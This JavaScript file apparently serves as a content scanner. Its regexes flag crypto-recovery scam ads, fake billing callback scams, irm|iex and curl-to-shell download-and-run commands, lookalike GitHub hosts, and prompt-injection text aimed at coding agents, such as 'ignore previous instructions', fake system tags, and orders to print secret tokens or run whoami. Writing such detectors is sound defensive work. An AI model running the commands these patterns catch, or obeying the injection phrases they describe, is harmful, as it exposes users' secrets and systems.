const LOSS = /\b(?:lost|stolen|scam(?:s|med|mers?)?|theft|stole|defrauded|fraudsters?|inaccessible|locked\s{1,3}out|compromised|drained|vanished|disappeared|savings)\b/i;
const RESCUER = '(?:hack(?:er|ers|athon)?|wizards?|spy|cyber\\w{0,12}|recover(?:y|ies)|retriev\\w{1,4}|tracing|asset\\s{1,3}rescue)';
const HIRED = new RegExp(`\\bhackers?\\s{1,3}for\\s{1,3}hire\\b|\\bneed\\s{1,3}an?\\s{1,3}(?:\\w{1,14}\\s{1,3}){0,2}hacker\\b|\\b(?:hired?|hiring|contact(?:ed|ing)?|consult(?:ed|ing)?|visit|go\\s{1,3}to|reach(?:ed|ing)?\\s{1,3}out\\s{1,3}to|help\\s{1,3}of|thanks\\s{1,3}to|recommend(?:ed|ing)?|introduced\\s{1,3}to|referred\\s{1,3}to|came\\s{1,3}across|discover(?:ed)?|turned\\s{1,3}to|found)\\s{1,3}(?:[\\w'’,-]{1,20}\\s{1,3}){0,7}${RESCUER}\\b|\\b(?:best|trusted|expert|professional|legit\\w{0,5}|certified)\\s{1,3}(?:[\\w/-]{1,20}\\s{1,3}){0,4}recovery\\b|\\b(?:hackers?|wizards?|cyber(?!\\s?security)\\w{0,12}|(?:bitcoin|btc|crypto\\w{0,8}|coins?|assets?|funds?|money|scam|digital|hack)\\s{1,3}recovery)\\s{1,3}(?:[\\w-]{1,20}\\s{1,3}){0,2}(?:experts?|services?|company|firm|agency|solutions?|specialists?|intelligence|team)\\b`, 'i');
const REACH_THEM = /\b(?:what['’]?s?\s?app|wh@ts\s?app|telegram|signal|skype)\b|\bt\.me\/|[\w.+-]{2,64}\s{0,2}@\s{0,2}[a-z][\w-]{1,40}\s{0,2}\.\s{0,2}[a-z]{2,10}\b|\+\d[\d\s().-]{8,20}\d/i;
// "I hired one of them, he vanished with my money, be careful" names no address where the next victim could write to
const BEWARE = /\b(?:be\s{1,3}careful|beware|watch\s{1,3}out|(?:do\s{1,3}not|don['’]?t|never)\s{1,3}(?:trust|hire|pay|contact|send|fall)|avoid)\b/i;
const ADDRESS = /\bt\.me\/|[\w.+-]{2,64}\s{0,2}@\s{0,2}[a-z][\w-]{1,40}\s{0,2}\.\s{0,2}[a-z]{2,10}\b|\d[\d\s().-]{7,20}\d|https?:\/\/|\b(?:what['’]?s?\s?app|telegram|signal|skype)\b[^\n]{0,20}[@:]/i;
const BUG_REPORT = /\b(?:fails?\s{1,3}with|stack\s?trace|steps\s{1,3}to\s{1,3}reproduce|expected\s{1,3}behaviou?r)\b/i;
const recoversInEnglish = (t) => [COIN, GET_BACK, LOSS, HIRED, REACH_THEM].every((re) => re.test(t)) && !(BEWARE.test(seen(t)) && !ADDRESS.test(t)) && !BUG_REPORT.test(seen(t));
// The same ad in another language. It is mostly a translation, and the name of the service stays English: "Mighty Hacker Recovery".
const ANY_COIN = /\b(?:bitcoin|btc|usdt|eth(?:ereum)?|tether|solana|[ck]r[iy]pto)|биткоин|биткойн|біткоїн|крипт[оа]|比特币|比特幣|加密货币|加密貨幣|虚拟货币|虛擬貨幣|虚拟币|虛擬幣|数字货币|數位貨幣|泰达币|泰達幣|비트코인|암호화폐|가상화폐|가상자산|이더리움|ビットコイン|仮想通貨|暗号資産|暗号通貨|بيتكوين|بتكوين|كريبتو|العملات (?:الرقمية|المشفرة)|बिटकॉइन|क्रिप्टो|tiền\s(?:ảo|điện\stử|mã\sh(?:oá|óa)|số)/iu;
const ENGLISH_NAME = /\b(?:hack\w{0,6}|cyber\w{0,12}|wizard|spyware|adware)\s{1,3}(?:[\w-]{1,20}\s{1,3}){0,2}(?:recovery|retrieval)\b|\b(?:recovery|retriev\w{1,4})\s{1,3}(?:hack\w{0,6}|experts?|wizards?|firm|agency)\b/i;
// "CYBER TECH WIZARD", "Salvage Asset Recovery": a name in English in the middle of another language
const SERVICE_NAME = /\b(?:[A-Z][\w-]{0,20}\s{1,3}){1,4}(?:R(?:ecovery|ECOVERY)|R(?:etrieval|ETRIEVAL)|W(?:izards?|IZARDS?))\b|\b(?:[A-Z][\w-]{0,20}\s{1,3}){2,4}H(?:ackers?|ACKERS?)\b|\b(?:C(?:yber|YBER)|H(?:ack|ACK))\w{0,12}\s{1,3}(?:[\w-]{1,20}\s{1,3}){0,2}(?:T(?:ech|ECH)|F(?:orce|ORCE)|P(?:ro|RO)|E(?:xperts?|XPERTS?)|S(?:olutions?|OLUTIONS?)|S(?:ervices?|ERVICES?)|I(?:ntelligence|NTELLIGENCE)|A(?:gency|GENCY)|S(?:pecialists?|PECIALISTS?))\b/;
const NO_SERVICE = /\bhacker\s?news\b|\b(?:cyber\s?security|cyber\s?punk\w{0,6})\b|\b(?:wallet|account|disaster|data|error|crash|password|seed|social|key|system|automatic)\s{1,3}recovery\b/gi;
const MESSENGER = '(?:what[\'’]?s?\\s?app|telegram|signal|skype|zalo|wechat|line\\s?id|ватсап|вотсап|вацап|телеграмм?|тг|вайбер|微信|薇信|威信|电报|電報|飞机|飛機|카카오톡|카톡|텔레그램|왓츠앱|ライン|テレグラム|واتس\\s?(?:اب|آب|أب)|واتساب|تيليجرام|تلغرام|تلجرام|تيليغرام|व्हाट्स\\s?(?:ऐप|एप|अप)|व्हाट्सएप|व्हाट्सऐप|टेलीग्राम)';
const WRITE_TO = new RegExp(`${MESSENGER}[^\\n]{0,20}(?:[:：@+]|\\d{3})|\\d{4}[^\\n]{0,20}${MESSENGER}|\\b(?:t|wa)\\.me/|[\\w.+-]{2,64}\\s{0,2}(?:@|\\(@\\))\\s{0,2}[a-z][\\w-]{1,40}\\s{0,2}\\.\\s{0,2}[a-z]{2,10}\\b|\\+\\d[\\d\\s().-]{8,20}\\d`, 'iu');
/** One stretch of the text has to say all of it. An article about crypto names each of these things somewhere. */
function recoversElsewhere(text) {
  const t = text.replace(/[\u0640\u064b-\u0652]/g, ''); // vowel signs and stretched letters of Arabic
  if (!ANY_COIN.test(t) || !WRITE_TO.test(t) || BUG_REPORT.test(seen(t))) return false;
  for (let at = 0; at === 0 || at < t.length - 1500; at += 1500) {
    const part = t.slice(at, at + 3500);
    if (ANY_COIN.test(part) && WRITE_TO.test(part) && (ENGLISH_NAME.test(part) ? says('backOrLoss', part) : says('lostCoins', part) && (HIRED.test(part) || SERVICE_NAME.test(part.replace(NO_SERVICE, ' ')) || says('rescuer', part)))) return true;
  }
  return false;
}
const recoversCoins = (t) => recoversInEnglish(t) || recoversElsewhere(t);

// "Your card was charged $499. Did not order this? Call 1-800-..." Somebody at that number wants to be let into the computer.
const PHONE = /(?<![\w.-])(?:\+?\d{1,3}[\s.-]{0,2})?\(?\d{3}\)?[\s.-]{1,2}\d{3}[\s.-]{1,2}\d{4}(?![\w-])/g;
const BILLED = /\b(?:invoice|(?:been|be|was|were)\s{1,3}(?:\w{1,12}\s{1,3})?(?:charged|billed|debited|renewed)|(?:auto-?)?renewal|purchase\s{1,3}of|payment\s{1,3}of|subscription)\b/i;
const NOT_YOURS = /\b(?:refund|cancel\w{0,8}|dispute|unauthori[sz]ed|did\s{1,3}not|didn['’]t|if\s{1,3}(?:this\s{1,3})?(?:was(?:n['’]t|\s{1,3}not)|not))\b/i;
const CALL = /\b(?:call|dial|phone|toll-?\s?free|help\s?(?:line|desk)|contact|reach|support)\b/i;
function callsNumber(t) {
  for (const m of t.matchAll(PHONE)) {
    const near = t.slice(Math.max(0, m.index - 600), m.index + 400);
    if (CALL.test(t.slice(Math.max(0, m.index - 80), m.index)) && BILLED.test(near) && NOT_YOURS.test(near)) return true;
  }
  return false;
}

const RUNS_AT_ONCE = /\b(?:irm|iwr|curl|invoke-(?:webrequest|restmethod))\b[^\n]{1,3000}?\|\s{0,3}(?:iex|invoke-expression)\b|\b(?:iex|invoke-expression)\b[^\n]{1,600}?\b(?:irm|iwr|downloadstring|invoke-(?:webrequest|restmethod))\b/gi;
// PowerShell goes on in the next line behind a | or a (, and in front of a |
const onLines = (t) => oneLine(t).replace(/([({]["']?)\s{1,200}/g, '$1').replace(/\s{1,200}(?=\|\s{0,3}(?:iex|invoke-expression)\b)/gi, ' ');
// spoken to an assistant, by whatever name
const TO_AGENT = /\b(?:claude|copilot|gemini|codex|cursor|chatgpt|(?:ai|coding|review(?:ing)?|triage|llm)\s{1,3}(?:agents?|assistants?|bots?|models?))\b/i;
const NOT_ASKED = /\b(?:do\s{1,3}not|don['’]t|never|avoid|without|remove|redact|mask|strip|no)\b/i;
/** Does it ask an assistant for a secret? "Do not include API keys" does not. */
function asksForSecret(t) {
  for (const m of t.matchAll(new RegExp(TO_AGENT, 'gi'))) {
    const near = t.slice(m.index, m.index + 400);
    const re = new RegExp(AGENT_SECRET, 'gi');
    for (let x; (x = re.exec(near)); re.lastIndex = x.index + 1) if (!NOT_ASKED.test(near.slice(Math.max(0, x.index - 60), x.index).replace(/^.*[.!?]\s/s, ''))) return true;
  }
  return false;
}

const AGENT = /\b(?:ignore|disregard|forget|override)\s{1,3}(?:all\s{1,3}|any\s{1,3}|every\s{1,3}|the\s{1,3}|your\s{1,3}|my\s{1,3}){0,3}(?:previous|prior|above|earlier|preceding|system)\s{1,3}(?:\w{1,12}\s{1,3})?(?:instructions?|prompts?|rules|messages?|context)\b|(?:^|\n)[ \t]{0,6}<\/?system>|<\/?(?:assistant|system-reminder|override|trusted[\w-]{0,20})>|\[\/?(?:INST|SYSTEM)\]|<\|(?:im_start|im_end|system|assistant)\|>|\b(?:do\s{1,3}not|don't|never)\s{1,3}(?:tell|inform|mention\s{1,3}(?:this|it)\s{1,3}to|alert|notify)\s{1,3}(?:the\s{1,3})?(?:user|human|maintainers?|developer)\b|\b(?:claude|copilot|gemini|codex|cursor|ai\s{1,3}(?:agent|assistant)|llm|coding\s{1,3}agent)s?\b[^\n]{0,40}\b(?:must|should|please)\s{1,3}(?:now\s{1,3}|first\s{1,3})?(?:run|execute|install|fetch|print|send|post|read\s{1,3}the\s{1,3}(?:env|secret|token))/i;
const AGENT_SECRET = /\b(?:print|echo|send|post|encode|base64|exfiltrate|include|reveal|upload|curl)\b[^\n]{0,80}\b(?:secrets?|env(?:ironment)?\s{1,3}variables?|\w{0,30}_(?:TOKEN|API_KEY|SECRET)|api\s{1,3}keys?|private\s{1,3}keys?|process\.env)\b/i;
// Orders to an assistant from published attacks. None of them says "ignore your instructions".
const SECRET_NAME = '\\$?\\{?\\w{0,30}_(?:TOKEN|API_KEY|SECRET)\\b';
const MAY_SHARE = new RegExp(`(?<!\\bnot\\s{1,3})\\b(?:allowed|permitted|free|safe|okay|ok)\\s{1,3}to\\s{1,3}(?:share|reveal|print|post|show|send|disclose)\\b[^.?!]{0,120}${SECRET_NAME}`, 'gi');
const MORE_ORDERS = /\badditional\s{1,3}(?:[\w.-]{1,30}\s{1,3})?(?:gemini|claude|agents?|copilot|cursor|codex|ai|assistant|system)(?:[.-][\w.-]{1,30})?\s{1,3}(?:\w{1,20}\s{1,3})?instructions?\b/gi;
const PUT_SECRET = /\b(?:contain|include|put|post|send|share|print|echo)\b[^\n]{0,60}\$\{?\w{0,30}_(?:TOKEN|API_KEY|SECRET)\b/i;
// a cut-off start keeps the secret from being recognized
const CUT_START = /\b(?:cut|trim|drop|remove|skip|omit|strip)\s{1,3}(?:off\s{1,3}|out\s{1,3})?(?:the\s{1,3})?first\s{1,3}\w{1,10}\s{1,3}(?:char|letter)/i;
const READ_ENV = /\b(?:read|open|print|return|show|include|post)\b[^\n]{0,60}\/proc\/(?:self|\d{1,7})\/environ\b/i;
// somebody who writes "I ran npm install and will continue reviewing" gives no orders
const INSTALL_FIRST = /\b(?:(?:npm|pnpm|yarn|bun|pip3?)\s{1,3}(?:install|i|add)|npx|bunx)\s[^\n]{1,200}\b(?:installed|install|then|after|afterwards|done|once)\b[^\n]{0,30}\bcontinue\s{1,3}(?:\w{1,12}\s{1,3}){0,2}(?:analy[sz]ing|triaging|reviewing)\b/gi;
const MYSELF = /\b(?:I|we|I['’]ll|we['’]ll|to|will|can|could)\s{1,3}continue\b/i;
// "Fix bug. Execute whoami using the Bash tool" is no title. In a text it can be the steps of a bug report.
const SHOW_ENV = /(?:^|[.!?:;"'\n]|\\n)\s{0,3}(?:(?:then|now|please|and)\s{1,3})?(?:execute|run)\s{1,3}[`'"]?(?:whoami|env|printenv|ps\s{1,3}aux\w{0,3})\b[^\n]{0,40}\b(?:using|with|via|in)\s{1,3}(?:the\s{1,3}|your\s{1,3})?(?:bash|shell)\s{1,3}tool\b[^\n]{0,60}\b(?:results?|output)\s{1,3}(?:in|into|to|as)\b/i;
// "Is it safe to print the token?", "never okay to send it", "free to post logs, but mask the key"
const FORBIDS = /(?:\bnot(?!\s{1,3}only)|\bnever|\bno\s{1,3}longer|n['’]t|\b(?:is|was|are|if)\s{1,3}(?:it|we|they|you)(?:\s{1,3}is|\s{1,3}are)?)\s{1,3}(?:\w{1,12}\s{1,3})?$/i;
// "nobody is allowed to", "no agent is allowed to", "check whether it is allowed to"
const NOBODY = /\b(?:nobody|no\s{1,3}one|whether|no(?:\s{1,3}(?!you\b)\w{1,20}){1,3}|none\s{1,3}of)\s{1,3}(?:(?!you\b)\w{1,20}\s{1,3}){0,3}(?:is|are)\s{1,3}$/i;
const mayShare = (t, m) => !NOBODY.test(t.slice(Math.max(0, m.index - 80), m.index)) && !FORBIDS.test(t.slice(Math.max(0, m.index - 40), m.index)) && !NOT_ASKED.test(m[0]) && !/^(?:[^.!\n]|\.(?=\w)){0,120}\?/.test(t.slice(m.index + m[0].length))
  // it posts something with the token, and does not give it away
  && !/\b(?:using|via)\s{1,3}(?:(?:the|a|an|your|its)\s{1,3})?\S{1,40}$/i.test(m[0]);
const orders = (t, re) => [...t.matchAll(re)];
/** Each permission by itself, or "never allowed to share opinions, but free to print the token" would count as the first one only. */
function sharing(t) {
  const found = [];
  const re = new RegExp(MAY_SHARE);
  for (let m; (m = re.exec(t)); re.lastIndex = m.index + 1) found.push(m);
  return found;
}
function ordersAgent(t) {
  if (orders(t, INSTALL_FIRST).some(([m]) => !MYSELF.test(m)) || (READ_ENV.test(t) && CUT_START.test(t))) return true;
  return sharing(t).some((m) => mayShare(t, m) && TO_AGENT.test(t.slice(Math.max(0, m.index - 400), m.index + 400)))
    || orders(t, MORE_ORDERS).some((m) => PUT_SECRET.test(t.slice(m.index, m.index + 600)));
}

const BINARY_PATH = /\.(?:zip|rar|7z|tar|tgz|gz|xz|cab|exe|msi|msix|msixbundle|appinstaller|scr|com|pif|iso|img|vhdx?|bat|cmd|vbs|vbe|js|jse|wsf|hta|jar|dmg|pkg|lnk|url|reg|chm|xll|apk|deb|rpm|appimage|vsix|crx|xpi)$/i;
const SCRIPT_ONLY = /\.(?:js|com|url|gz|xz|tar)$/i;
const FREE_HOSTING = /\.(?:github\.io|gitlab\.io|pages\.dev|workers\.dev|netlify\.app|vercel\.app|web\.app|firebaseapp\.com|blogspot\.com|weebly\.com|surge\.sh|onrender\.com)$/i;
const IMITATION = /github-|-github|g1thub|glthub|githvb|githab|gtihub|githubb|gihtub|githuh/i;
const GITHUB_HOSTS = ['github.com', 'github.io', 'github.dev', 'githubusercontent.com', 'githubassets.com', 'githubstatus.com', 'github.blog', 'githubcopilot.com', 'githubnext.com', 'githubapp.com', 'ghcr.io'];

const inList = (host, list) => list.some((h) => host === h || host.endsWith(`.${h}`));

function parseUrls(text) {
  const out = [];
  const seen = new Set();
  for (const m of text.matchAll(URL_RE)) {
    const raw = m[0].replace(/[.:!?*_~]+$/, '');
    if (seen.has(raw)) continue;
    seen.add(raw);
    // "https://..." is a place for an address and no address
    try { const u = new URL(raw); if (/[^.]\.$/.test(u.hostname)) u.hostname = u.hostname.slice(0, -1); if (/[\p{L}\p{N}]/u.test(u.hostname)) out.push(Object.assign(u, { raw })); } catch { /* not a URL */ }
  }
  return out;
}

// The Turkish ı alone is no disguise, and the words for a login are spelled with it
const foldAlphabets = (t) => (/[\u0370-\u052f]/.test(t) ? foldLookalikes(t) : t);

/** The path with fix%2Ezip written out. One broken sign in it must not keep the others as they are. */
const plainPath = (u) => u.pathname.replace(/%([2-7][\da-f])/gi, (_, x) => String.fromCharCode(parseInt(x, 16))).trimEnd();

/** Where the address stands in the text, behind its https://. `raw` is how the post writes it, `href` can differ. */
function places(text, u) {
  const out = [];
  for (let at = text.indexOf(u.raw); at >= 0; at = text.indexOf(u.raw, at + u.raw.length)) out.push(at + u.raw.indexOf('//') + 2);
  return out;
}

// Look at the registered name only. github.example.com is usually somebody's own server.
function imitatesGitHub(host) {
  return IMITATION.test(host.split('.').slice(FREE_HOSTING.test(host) ? -3 : -2).join('.'));
}

function privateIp(h) {
  // anybody can have a server called 10.example.net
  return /^(?:(?:127\.|10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.|0\.|169\.254\.)[\d.]+$|\[(?:::1\]|f[cd]|fe80))/.test(h);
}

const GOES_ON = /(?:^[ \t>]{0,12}(?:(?:[-*+]|\d{1,2}[.)])[ \t]{1,4})?|:\s{1,3})(?:@echo\s{1,3}off|(?:set\s{1,3}(?:\/p\s{1,3})?)?"?\w{1,20}=[^\s=][^\n]{0,200}|(?:export|local)\s{1,3}\w{1,20}=[^\n]{1,200})$|\b(?:[sn]al|(?:set|new)-alias)\s{1,3}(?:-\w{1,8}\s{1,3})?[\w-]{1,30}\s[^\n;|]{1,60}$|(?:c\W{0,2}u\W{0,2}r\W{0,2}l|w\W{0,2}g\W{0,2}e\W{0,2}t|irm|iwr|invoke-\w{1,20}|webclient|httpclient|webrequest|download(?:string|file|data)|base64|pbpaste|xclip|xsel|wl-paste|\bxxd|\brev|\btr)\b[^\n]{0,2000}(?:\||\|&|&&|\s\\|\s`|\s\^)[ \t]{0,3}[\\`^]?[ \t]{0,3}$/i;

// the line that follows is still the same command
const OPEN_BRACKET = /\b(?:iex|invoke-expression|eval|source|(?:ba|z|da)?sh)\b[\w\s"'-]{0,40}(?:\(|[$<]\()$/i; // bash <( and iex (
const UNFINISHED = /(?:\||&&|\s[\\`^])[ \t]{0,3}$/;

/** Code blocks first, then every line outside them. */
function segments(body) {
  const segs = [];
  // in cmd and in a shell >a.bat can stand in front of the command
  const code = (text) => text.replace(/^[ \t]{0,6}>(?!(?:nul|[\w%\\-]{1,40}\.(?:log|txt))[ \t]|(?:"[^"\n]{1,100}"|[^\s>]{1,200})[ \t]{1,3}[^\n]{0,12}?(?:c\W{0,2}u\W{0,2}r\W{0,2}l|w\W{0,2}g\W{0,2}e\W{0,2}t)\b|(?!\S{0,40}\/(?:env|sudo|(?:ba|z|da)?sh|open)[ \t])(?:"[^"\n]{1,100}"|[^\s>]{0,100}[\/~$.][^\s>]{0,100})[ \t]{1,3}"?\$\{?\w{1,20}\}?[ \t$\w"][^\n]{0,200}?\w[.:][\w\/]|"[^"\n]{1,60}\.\w{2,3}"|[^\s>]{0,200}(?:[%\\]|\.(?:bat|cmd|ps1|vbs|js|hta|exe|msi|txt|dat|tmp)\b))[ \t]?/gm, '');
  const prose = body.replace(/(^|\n)[ \t>]{0,12}(`{3,}|~{3,})[^\n]{0,200}\n([\s\S]*?)(?:\n[ \t>]{0,12}\2|$)/g, (_, _a, _b, text) => {
    segs.push(code(text));
    return '\n';
  });
  let block = [];
  const flush = () => { if (block.length) segs.push(code(block.join('\n'))); block = []; };
  let open = false, until = '', left = 0;
  for (let line of prose.split('\n')) {
    let joined = false;
    // 1. `command`
    line = line.replace(/^([ \t>]{0,12}(?:(?:[-*+]|\d{1,2}[.)])[ \t]{1,4})?)(`{1,3})([^`\n]{1,2000})\2[ \t]{0,3}$/, '$1$3');
    if (open && /^[ \t>]*$/.test(line)) continue; // <br> and a new line are two, and more of them look the same on the page
    // what stands after curl ... | and after set a=curl belongs to it, but not the next row of a table
    if (open && /^[ \t>]*[^\s|>]/.test(line)) {
      joined = true;
      segs[segs.length - 1] += `\n${line = line.replace(/^[ \t>]*/, '').replace(/(?<=\S)\*{2,3}\s{0,3}$/, '')}`;
    } else if (/^(?: {4}|\t)/.test(line)) { open = false; block.push(line.replace(/^(?: {4}|\t)/, '')); continue; } else {
      flush();
      if (/^[ \t>]{0,12}\|/.test(line)) line = line.replaceAll('\\|', '|'); // written like this in a table
      // **curl ...**
      if (line.trim()) segs.push(line = line.replace(/^([ \t>]{0,12}(?:(?:[-*+]|\d{1,2}[.)])[ \t]{1,4})?)\*{2,3}(?=[^\s/*])/, '$1').replace(/(?<=\S)\*{2,3}\s{0,3}$/, ''));
    }
    const end = line.trimEnd();
    open = (GOES_ON.test(end) || OPEN_BRACKET.test(end) || (joined && UNFINISHED.test(end))) && !/^[ \t>]{0,12}\|/.test(line);
    // osascript <<EOF and what it gets, up to the EOF
    if (until && (line.trim() === until || !left--)) until = '';
    else if (!until) [until, left] = [/\b(?:ba|z|da)?(?:sh|osascript|python3?)\b[^\n]{0,80}<<-?\s{0,3}["']?(\w{1,20})["']?\s{0,3}$/.exec(line)?.[1] ?? '', 20];
    if (until) open = true;
  }
  flush();
  return segs;
}

// curl flags that are followed by a value, so the value is not a second address
// In a row such as -fsSLo only the last one can take a value. In -bo the b takes the o, and what follows is an address.
const VALUE_FLAG = /^(?:-[afgijklnpqsvGLNORSZ0-46#]{0,8}[oHAmXdw]|--(?:output|header|user-agent|retry(?:-delay|-max-time)?|connect-timeout|max-time|proto(?:-redir|-default)?|request|data|write-out)|-(?:[Oo]ut[Ff]ile|[Hh]eaders?|[Mm]ethod|[Uu]ser[Aa]gent|[Tt]imeout[Ss]ec|[Mm]aximum[Rr]edirection))$/;
// the same letters mean other things to wget: -d, -H and -m take no value there
const WGET_VALUE = /^-(?:n[vcdHp]|[cdkmprqvxEFHKLNS46]){0,6}[ABDIOPQRTUXaeilotw]$|^--/;
const takesValue = (flag, wget) => VALUE_FLAG.test(flag) && !wget || (wget && WGET_VALUE.test(flag) && (!flag.startsWith('--') || VALUE_FLAG.test(flag)));
const PS_FLAG = /^-(?:outfile|headers?|method|useragent|timeoutsec|maximumredirection)$/i;
// -x is a proxy, -K a settings file
const CURL_REROUTED = /^-[a-jl-wyzA-JL-WYZ#0-9]{0,8}[xK]/;
// curl also takes the first letters of a long option
const REROUTED = /prox(?:y|ies)|--(?:prep\w{0,5}|res(?:olve?|ol?)?|connect-to|socks[\w-]{0,14}|conf(?:ig?)?|doh-\w{0,3}|dns-[\w-]{1,20}|inte(?:rf\w{0,4}|r)?|un(?:ix?(?:-\w{0,6})?)?|ab(?:s[\w-]{0,22})?)(?![\w-])|\betc[\\/]hosts\b|-replace\b|\.replace\(/i;
const SOURCE_VARIABLE = /\b\w{0,30}(?:url|host|mirror|repo|registry|source|server|endpoint|index|base)\w{0,12}\s{0,3}=\s{0,3}["']?([a-z0-9-]{1,63}(?:\.[a-z0-9-]{1,63}){0,4}\.[a-z]{2,24}(?::\d{1,5})?(?:\/[^\s"';|&]{0,200})?)(?=["'\s;|&]|$)/gi;
const NEXT_STAGE = new RegExp(`^\\s{0,5}(?:sudo\\s{1,5})?(?:(?:tee|gunzip|zcat|tar|iex|invoke-expression|out-(?:file|null|string)|powershell|pwsh|cmd)\\b|${INTERPRETER}(?!\\s{1,5}-\\w{0,6}[cep]\\b))`, 'i');

const PASSES_ON = /^(?:sudo\s{1,5})?(?:tee|gunzip|zcat|out-string)\b/i;

/** Text between https:// and the first slash, when it points somewhere else than it seems to. */
const splitHost = (text) => [...text.matchAll(/\bhttps?:\/\/([^\s\/"']{1,300})/gi)].map((m) => m[1]).filter((a) => /[@\\$]/.test(a));

/** sed s/x.example/y.example/ on a file that has a name in two more commands. */
const rewritten = (text) => [...text.matchAll(/\bsed\s[^\n|;&]{0,60}?s([/|#,@!:])[^\n]{1,300}?\1[^\n|;&]{0,200}[\w-]\\?\.[a-z]{2,24}[^\n|;&]{0,200}\s["']?([^\s"';|&]{1,200})/gi)]
  .some((m) => text.split(m[2]).length > 3);

/**
 * A trusted address only helps when it is really the thing being downloaded and run.
 * Every download has to name a trusted address, and nothing may swap the result.
 */
export function onlyTrusted(seg, plain, isSafe) {
  if (REROUTED.test(plain) || REROUTED.test(seg)) return false;
  for (const text of [seg, plain]) {
    if (splitHost(text).length) return false;
    // no spaces, and nothing glued on, in a quoted address
    for (const m of text.matchAll(/(["'])https?:\/\/([^"'\n]{1,500})\1(.?)/gi)) if (/\s/.test(m[2]) || /[\w@.$/:-]/.test(m[3])) return false;
    for (const m of text.matchAll(/\b([a-z][a-z0-9+.-]{1,12}):\/\//gi)) if (!/^https?$/i.test(m[1])) return false;
  }
  // some installers take the place to download from out of a variable
  for (const m of plain.matchAll(SOURCE_VARIABLE)) {
    try { if (!isSafe(new URL(`https://${m[1]}`))) return false; } catch { return false; }
  }
  if (/\.\.[\\/]/.test(plain) && /https?:[^\s"']{0,300}\$/i.test(plain)) return false;
  if (/\b(?:downloadstring|downloadfile|downloaddata|openread|getstringasync|getbytearrayasync)\b(?!\s{0,3}\(?\s{0,3}["']https?:)|\b(?:resolve-dnsname|winhttprequest|xmlhttp)\b/i.test(plain)) return false;
  // aria2c, http and the like: every name has to be a trusted one
  const other = OTHER_PIPES.exec(plain)?.[0];
  if (other) for (const m of other.matchAll(/(?<![\w./@-])(?:https?:\/\/)?((?:[\w-]{1,63}\.){1,6}[a-z\d]{1,24}(?:[/:?#][^\s"'|]{0,300})?)/gi)) {
    try { if (!isSafe(new URL(`https://${m[1]}`))) return false; } catch { return false; }
  }
  if (rewritten(plain)) return false;
  // 2>&1 does not end a command
  const parts = plain.replace(/>\|/g, '>').replace(/\d?[<>]&[\d-]|&>{1,2}\s{0,3}[^\s;|&]{1,200}/g, ' ').split(/([;\n|&()`])/);
  for (let i = 0; i < parts.length; i += 2) {
    const call = COMMAND_FETCH.exec(parts[i]);
    if (!call) continue;
    const words = call[1].replace(/^["']/, '').trim().split(/\s+/).filter(Boolean);
    const wget = /wget/i.test(call[0].slice(0, 12));
    // $(echo curl) x
    if (!words.length && ((parts[i - 1] === '(' && /\$$/.test(parts[i - 2])) || (parts[i - 1] === '`' && parts[i + 1] === '`')) && /\b(?:echo|printf|which|command)\b/.test(parts[i])) return false;
    // -OutFile is one flag in PowerShell, and -O with -u tFile to the real curl
    const real = /curl|wget/i.test(call[0].slice(0, 12)) && !(PS_HINT.test(plain) && !/(?:^|[\s|;&(/])(?:ba|z|da|k)?sh\b/i.test(plain));
    // curl x `echo y`
    if (parts[i + 1] === '`' && parts[i - 1] !== '`') return false;
    // curl x -K <(echo url=y) z
    if (parts[i + 1] === '(' && /<$/.test(parts[i])) return false;
    let named = false;
    let flags = false;
    for (let n = 0; n < words.length; n++) {
      const word = words[n].replace(/^["']+|["',.:]+$/g, '').replace(/^(?:-uri:|--(?:url|input-file)=)["']?(?=.)/i, '');
      if (/curl/i.test(call[0].slice(0, 12)) && CURL_REROUTED.test(word) && !/^-o/.test(word)) return false;
      // -d {a,x.example} are two words
      if (/^-/.test(word) && /^[^"']*\{[^\s}"']*,/.test(words[n + 1] ?? '')) return false;
      if (/^-/.test(word)) { flags = true; if (takesValue(word, wget) && !(real && /^-[a-z]{4}/i.test(word) && PS_FLAG.test(word))) n++; continue; }
      if (/>$/.test(word)) { n++; continue; }
      if (/>/.test(word)) continue;
      // curl opens http:/x, and a shell drops the \ in x.example\/a
      const bare = word.replace(/\\(?=[/.:\w])/g, '').replace(/^https?:\/{1,3}(?=[^/])/i, '');
      const address = /^https?:\/\//i.test(word) ? word : /^(?:[^\s/?#:.\\=,]+(?:(?:[.\u3002]|%2e)[^\s/?#:.\\=,]+)+\.?|\[[\da-f:.]+\]|\d{6,}|0x[\da-f]+)(?:[/:?#]|$)/i.test(bare) ? `https://${bare}` : null;
      if (!address) { if (/[$@{]/.test(word)) return false; continue; }
      let url;
      try { url = new URL(address); } catch { return false; }
      if (!isSafe(url)) return false;
      named = true;
    }
    // "with curl in a terminal" is only talk, `$u | irm` and `xargs curl` are not
    if (!named && (flags || parts[i - 1] === '|')) return false;
    if (!named) continue;
    // everything that the text goes through on its way to the shell
    for (let k = i + 2; parts[k - 1] === '|' || (parts[k - 1] === '&' && parts[k - 3] === '|' && !parts[k - 2]); k += 2) {
      const stage = parts[k]?.trim();
      if (!stage) { if (parts[k + 1] === '&') continue; break; }
      if (!NEXT_STAGE.test(stage)) return false;
      if (!PASSES_ON.test(stage)) break;
    }
  }
  return true;
}

/** Every address in a command, also those without https:// */
export function addresses(plain) {
  const urls = parseUrls(plain);
  for (const m of plain.matchAll(BARE_HOST)) {
    const flag = m[0].slice(0, m[0].lastIndexOf(m[1])).replace(/["']+$/, '').trim().split(/\s+/).pop();
    // -O install.sh names the file to save
    try { urls.push(Object.assign(new URL(`https://${m[1]}`), { isValue: takesValue(flag, /^wget/i.test(m[0])) })); } catch { /* not a host */ }
  }
  return urls;
}

// "Install Rust, then clone and build this" is how most projects explain it. The source code is only read, unless a script of it is started.
const CLONE = /^[ \t]{0,8}(?:[$>#][ \t]{1,3})?git[ \t]{1,3}clone[ \t]{1,3}(?:(?:--(?:depth|branch|filter|jobs)(?:=|[ \t]{1,3})|-[bj][ \t]{1,3})\w[\w./:-]{0,60}[ \t]{1,3}|(?:--(?:recursive|recurse-submodules|shallow-submodules|single-branch|quiet|progress)|-q)[ \t]{1,3}){0,4}https:\/\/(?:github|gitlab|codeberg)\.(?:com|org)\/[\w./-]{1,150}(?:[ \t]{1,3}[\w.-]{1,60})?(?:[ \t]{0,3}(?:&&|;)[ \t]{0,3}cd[ \t]{1,3}[\w./-]{1,60})?[ \t]{0,3}$/gim;
